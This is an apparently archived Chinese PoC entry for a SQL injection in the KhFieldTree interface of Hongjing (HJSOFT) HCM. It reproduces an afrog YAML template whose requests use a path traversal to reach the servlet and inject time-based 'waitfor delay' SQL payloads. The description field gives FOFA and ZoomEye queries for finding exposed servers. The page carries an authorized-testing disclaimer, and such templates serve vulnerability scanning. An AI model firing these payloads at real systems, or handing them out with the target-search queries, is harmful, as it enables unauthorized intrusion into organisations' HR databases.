---
title: 'potential-hjsoft-hcm-khfieldtree-sqli: 宏景HCM KhFieldtree接口SQL注入[需手工验证]'
cve: ''
severity: 高危
type: ''
vendor: 宏景
product: 宏景HCM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/potential-hjsoft-hcm-khfieldtree-sqli.yaml
biupoc_url: https://poc.biu.life/ti/_1KIIO6wNb0y2sacdA1hJd8YJNNq9vRKJWvTkP0eL0JnlJKZk3PRy6Lv7BfimyvmhRPpAvelZKG444VhGdHcze383tbcLwb50jD5ctcnw8Ldom4yUpbHD5ZESU85H32ObSSSUcwxzKUcu_cFPA9WwOw
references:
- https://blog.csdn.net/qq_40550150/article/details/137384668
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E5%AE%8F%E6%99%AF-HCM-codesettree-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E-CNVD-2023-0874.md
- https://rivers.chaitin.cn/blog/cq70jnqp1rhtmlvvdo60
- https://www.cnblogs.com/pursue-security/p/17704093.html
- https://github.com/0day404/HV-2024-POC/blob/main/%E5%AE%8F%E6%99%AFHCM-codesettree%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/projectdiscovery/nuclei-templates/issues/7985
- https://gitea.com/Run0nceEx/POC/src/branch/main/%E5%AE%8F%E6%99%AFOA
- https://github.com/adysec/POC/blob/main/wpoc/%E5%AE%8F%E6%99%AFOA/%E5%AE%8F%E6%99%AFHCM%E7%B3%BB%E7%BB%9Ffieldsettree%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
---

# potential-hjsoft-hcm-khfieldtree-sqli: 宏景HCM KhFieldtree接口SQL注入[需手工验证]

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_1KIIO6wNb0y2sacdA1hJd8YJNNq9vRKJWvTkP0eL0JnlJKZk3PRy6Lv7BfimyvmhRPpAvelZKG444VhGdHcze383tbcLwb50jD5ctcnw8Ldom4yUpbHD5ZESU85H32ObSSSUcwxzKUcu_cFPA9WwOw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：宏景HCM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="HJSOFT-HCM"zoomeye: app:"宏景 HCM"

## PoC

```yaml
id: potential-hjsoft-hcm-khfieldtree-sqli

info:
  name: 宏景HCM KhFieldtree接口SQL注入[需手工验证]
  author: zan8in
  severity: critical
  verified: true
  potential: true
  description: |-
    fofa: app="HJSOFT-HCM"
    zoomeye: app:"宏景 HCM"
  tags: hjsoft,sqli
  created: 2023/10/18

rules:
  r0:
    request:
      method: GET
      path: /templates/attestation/%2e%2e/%2e%2e/servlet/performance/KhFieldTree?pointsetid=-1&subsys_id=11'waitfor+delay+'0:0:10'
    expression: response.status == 200 && response.latency <= 12000 &&  response.latency >= 10000
  r1:
    request:
      method: GET
      path: /templates/attestation/%2e%2e/%2e%2e/servlet/performance/KhFieldTree?pointsetid=-1&subsys_id=11'waitfor+delay+'0:0:6'
    expression: response.status == 200 && response.latency <= 8000 &&  response.latency >= 6000
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_potential-hjsoft-hcm-khfieldtree-sqli-宏景hcm-khfieldtree接口sql注入-需手工验证.yaml`](../../pocs/2025/2025_potential-hjsoft-hcm-khfieldtree-sqli-宏景hcm-khfieldtree接口sql注入-需手工验证.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/potential-hjsoft-hcm-khfieldtree-sqli.yaml
- https://blog.csdn.net/qq_40550150/article/details/137384668
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E5%AE%8F%E6%99%AF-HCM-codesettree-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E-CNVD-2023-0874.md
- https://rivers.chaitin.cn/blog/cq70jnqp1rhtmlvvdo60
- https://www.cnblogs.com/pursue-security/p/17704093.html
- https://github.com/0day404/HV-2024-POC/blob/main/%E5%AE%8F%E6%99%AFHCM-codesettree%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/projectdiscovery/nuclei-templates/issues/7985
- https://gitea.com/Run0nceEx/POC/src/branch/main/%E5%AE%8F%E6%99%AFOA
- https://github.com/adysec/POC/blob/main/wpoc/%E5%AE%8F%E6%99%AFOA/%E5%AE%8F%E6%99%AFHCM%E7%B3%BB%E7%BB%9Ffieldsettree%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
